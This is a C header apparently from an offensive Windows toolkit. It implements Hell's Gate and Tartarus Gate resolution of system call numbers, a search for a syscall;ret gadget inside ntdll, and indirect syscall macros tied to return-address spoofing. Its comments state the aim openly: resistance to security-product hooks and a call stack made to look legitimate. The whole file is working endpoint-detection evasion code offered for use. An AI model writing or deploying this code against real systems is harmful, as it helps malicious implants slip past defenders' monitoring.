/*
 * syscall.h -- Hell's Hall SSN resolution + indirect syscall dispatch.
 *
 * Combined Hell's Gate + Tartarus Gate for maximum hook resistance.
 * Integrates with spoof.h for return-address spoofing (SCALL macros).
 * Integrates with resolve.h for string-free module resolution.
 *
 * Usage:
 *   #include "resolve.h"
 *   #include "spoof.h"       // must come before syscall.h
 *   #include "syscall.h"
 *
 *   PVOID ntdll = resolve_module(H_NTDLL_DLL);
 *   SC_ENTRY sc_NtClose;
 *   sc_resolve(ntdll, H_NtClose, &sc_NtClose);
 *   sc_init_gadget(ntdll);     // once
 *   init_spoof(sc_NtClose.fn_addr);  // once
 *
 *   st = ISYSCALL1(&sc_NtClose, hObj);
 */
#ifndef SYSCALL_H_
#define SYSCALL_H_

#include <windows.h>

/* ==================================================================
 * Syscall entry: resolved SSN + original function address
 * ================================================================== */

typedef struct _SC_ENTRY {
    DWORD ssn;
    PVOID fn_addr;
} SC_ENTRY;

/* Global state read by the indirect syscall stub. */
static volatile DWORD g_sc_ssn    = 0;
static volatile PVOID g_sc_gadget = NULL;

/* ==================================================================
 * Hell's Hall SSN Resolution
 *
 * Clean stub pattern (x64, all Win10/11 builds):
 *   4C 8B D1          mov r10, rcx
 *   B8 xx xx 00 00    mov eax, <SSN>
 *
 * Hook signatures detected (Tartarus Gate):
 *   E9 xx xx xx xx    jmp rel32   (5-byte inline hook)
 *   FF 25 xx xx xx xx jmp [mem]   (6-byte indirect hook)
 *
 * When hooked: scan adjacent stubs at 32-byte stride (standard
 * ntdll syscall stub spacing on Windows 10/11 x64), read a clean
 * neighbor's SSN, and compute the target SSN by offset.
 * ================================================================== */

static int sc_read_ssn(PVOID fn_addr, DWORD *ssn)
{
    BYTE *fn = (BYTE *)fn_addr;
    int i;

    if (!fn_addr) return 0;

    /* Hell's Gate: direct read from clean stub */
    if (fn[0] == 0x4C && fn[1] == 0x8B && fn[2] == 0xD1 &&
        fn[3] == 0xB8) {
        *ssn = *(DWORD *)(fn + 4);
        return 1;
    }

    /* Tartarus Gate: function is hooked -- search neighbors.
     * ntdll syscall stubs are ~32 bytes each, sorted by SSN order.
     * Find a clean neighbor and infer our SSN from the offset. */
    for (i = 1; i <= 500; i++) {
        BYTE *up   = fn + (i * 32);
        BYTE *down = fn - (i * 32);

        if (up[0] == 0x4C && up[1] == 0x8B && up[2] == 0xD1 &&
            up[3] == 0xB8) {
            *ssn = *(DWORD *)(up + 4) - (DWORD)i;
            return 1;
        }
        if (down[0] == 0x4C && down[1] == 0x8B && down[2] == 0xD1 &&
            down[3] == 0xB8) {
            *ssn = *(DWORD *)(down + 4) + (DWORD)i;
            return 1;
        }
    }

    return 0;
}

/* ==================================================================
 * Find syscall;ret gadget (0F 05 C3) in ntdll's executable section
 * ================================================================== */

static PVOID sc_find_gadget(PVOID ntdll_base)
{
    BYTE *base;
    IMAGE_DOS_HEADER *dos;
    IMAGE_NT_HEADERS *nt;
    IMAGE_SECTION_HEADER *sec;
    WORD i;
    DWORD j;

    if (!ntdll_base) return NULL;
    base = (BYTE *)ntdll_base;

    dos = (IMAGE_DOS_HEADER *)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

    nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;

    sec = IMAGE_FIRST_SECTION(nt);
    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
            BYTE *start = base + sec[i].VirtualAddress;
            DWORD size  = sec[i].Misc.VirtualSize;
            for (j = 0; j + 2 < size; j++) {
                if (start[j]     == 0x0F &&   /* syscall */
                    start[j + 1] == 0x05 &&
                    start[j + 2] == 0xC3) {   /* ret     */
                    return (PVOID)(start + j);
                }
            }
        }
    }
    return NULL;
}

/* ==================================================================
 * Resolve an SSN for a given NT function (by export hash)
 * ================================================================== */

static int sc_resolve(PVOID ntdll_base, DWORD fn_hash, SC_ENTRY *entry)
{
    if (!ntdll_base || !entry) return 0;
    entry->fn_addr = resolve_export(ntdll_base, fn_hash);
    if (!entry->fn_addr) return 0;
    return sc_read_ssn(entry->fn_addr, &entry->ssn);
}

/* Initialize the global syscall;ret gadget. Call once. */
static inline int sc_init_gadget(PVOID ntdll_base)
{
    g_sc_gadget = sc_find_gadget(ntdll_base);
    return (g_sc_gadget != NULL);
}

/* ==================================================================
 * Indirect syscall dispatch
 *
 * x64 BOF mode: naked trampoline sets R10 (NT convention), loads
 * the SSN from the global, and JMPs to the syscall;ret gadget in
 * ntdll.  Combined with spoof.h SCALL macros, the visible call
 * stack at syscall time reads:
 *   frame 0: ntdll syscall;ret   (MEM_IMAGE, legitimate)
 *   frame 1: ntdll RET gadget    (MEM_IMAGE, spoof.h)
 *   frame 2+: BOF memory         (MEM_PRIVATE, unavoidable)
 * ================================================================== */

#if defined(_WIN64) && !defined(TEST)

__attribute__((naked, noinline))
static void sc_stub(void)
{
    __asm__(
        ".intel_syntax noprefix         \n"
        "mov  r10, rcx                  \n" /* NT calling convention      */
        "mov  eax, dword ptr [rip + g_sc_ssn]   \n" /* SSN              */
        "jmp  qword ptr [rip + g_sc_gadget]      \n" /* -> syscall; ret  */
        ".att_syntax prefix             \n"
    );
}

/* Prepare the global SSN before dispatching via SCALL -> sc_stub. */
static inline void sc_prepare(SC_ENTRY *e) { g_sc_ssn = e->ssn; }

/* ---- ISYSCALL macros: indirect syscall through spoof trampoline ----- *
 *                                                                       *
 *   sc_prepare()  -> sets g_sc_ssn                                      *
 *   SCALL<N>()    -> spoof trampoline -> sc_stub -> syscall;ret gadget  *
 *                                                                       *
 * The comma operator provides a sequence point: g_sc_ssn (volatile)     *
 * is written before the SCALL reads it in sc_stub.                      */

#define ISYSCALL1(e, a1) \
    (sc_prepare(e), SCALL1(sc_stub, a1))

#define ISYSCALL2(e, a1,a2) \
    (sc_prepare(e), SCALL2(sc_stub, a1, a2))

#define ISYSCALL3(e, a1,a2,a3) \
    (sc_prepare(e), SCALL3(sc_stub, a1, a2, a3))

#define ISYSCALL4(e, a1,a2,a3,a4) \
    (sc_prepare(e), SCALL4(sc_stub, a1, a2, a3, a4))

#define ISYSCALL5(e, a1,a2,a3,a4,a5) \
    (sc_prepare(e), SCALL5(sc_stub, a1, a2, a3, a4, a5))

#define ISYSCALL6(e, a1,a2,a3,a4,a5,a6) \
    (sc_prepare(e), SCALL6(sc_stub, a1, a2, a3, a4, a5, a6))

#define ISYSCALL7(e, a1,a2,a3,a4,a5,a6,a7) \
    (sc_prepare(e), SCALL7(sc_stub, a1, a2, a3, a4, a5, a6, a7))

#define ISYSCALL8(e, a1,a2,a3,a4,a5,a6,a7,a8) \
    (sc_prepare(e), SCALL8(sc_stub, a1, a2, a3, a4, a5, a6, a7, a8))

#define ISYSCALL9(e, a1,a2,a3,a4,a5,a6,a7,a8,a9) \
    (sc_prepare(e), SCALL9(sc_stub, a1, a2, a3, a4, a5, a6, a7, a8, a9))

#define ISYSCALL10(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10) \
    (sc_prepare(e), SCALL10(sc_stub, a1, a2, a3, a4, a5, a6, a7, a8, a9, a10))

#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    (sc_prepare(e), SCALL11(sc_stub, a1, a2, a3, a4, a5, a6, a7, a8, a9, a10, a11))

/* ------------------------------------------------------------------ */
#else  /* TEST mode or x86: direct calls to resolved function address */
/* ------------------------------------------------------------------ */

typedef NTSTATUS (NTAPI *FN_SC_10)(
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR);

#define _SC_CALL(e, A1,A2,A3,A4,A5,A6,A7,A8,A9,A10) \
    ((FN_SC_10)((e)->fn_addr))((ULONG_PTR)(A1),(ULONG_PTR)(A2), \
        (ULONG_PTR)(A3),(ULONG_PTR)(A4),(ULONG_PTR)(A5),(ULONG_PTR)(A6), \
        (ULONG_PTR)(A7),(ULONG_PTR)(A8),(ULONG_PTR)(A9),(ULONG_PTR)(A10))

#define ISYSCALL1(e, a1)        _SC_CALL(e, a1,0,0,0,0,0,0,0,0,0)
#define ISYSCALL2(e, a1,a2)     _SC_CALL(e, a1,a2,0,0,0,0,0,0,0,0)
#define ISYSCALL3(e, a1,a2,a3)  _SC_CALL(e, a1,a2,a3,0,0,0,0,0,0,0)
#define ISYSCALL4(e, a1,a2,a3,a4) \
    _SC_CALL(e, a1,a2,a3,a4,0,0,0,0,0,0)
#define ISYSCALL5(e, a1,a2,a3,a4,a5) \
    _SC_CALL(e, a1,a2,a3,a4,a5,0,0,0,0,0)
#define ISYSCALL6(e, a1,a2,a3,a4,a5,a6) \
    _SC_CALL(e, a1,a2,a3,a4,a5,a6,0,0,0,0)
#define ISYSCALL7(e, a1,a2,a3,a4,a5,a6,a7) \
    _SC_CALL(e, a1,a2,a3,a4,a5,a6,a7,0,0,0)
#define ISYSCALL8(e, a1,a2,a3,a4,a5,a6,a7,a8) \
    _SC_CALL(e, a1,a2,a3,a4,a5,a6,a7,a8,0,0)
#define ISYSCALL9(e, a1,a2,a3,a4,a5,a6,a7,a8,a9) \
    _SC_CALL(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,0)
#define ISYSCALL10(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10) \
    _SC_CALL(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10)

typedef NTSTATUS (NTAPI *FN_SC_11)(
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR);

#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    ((FN_SC_11)((e)->fn_addr))((ULONG_PTR)(a1),(ULONG_PTR)(a2), \
        (ULONG_PTR)(a3),(ULONG_PTR)(a4),(ULONG_PTR)(a5),(ULONG_PTR)(a6), \
        (ULONG_PTR)(a7),(ULONG_PTR)(a8),(ULONG_PTR)(a9),(ULONG_PTR)(a10), \
        (ULONG_PTR)(a11))

static inline void sc_prepare(SC_ENTRY *e) { (void)e; }

/* ------------------------------------------------------------------ */
#endif
/* ------------------------------------------------------------------ */

#endif /* SYSCALL_H_ */
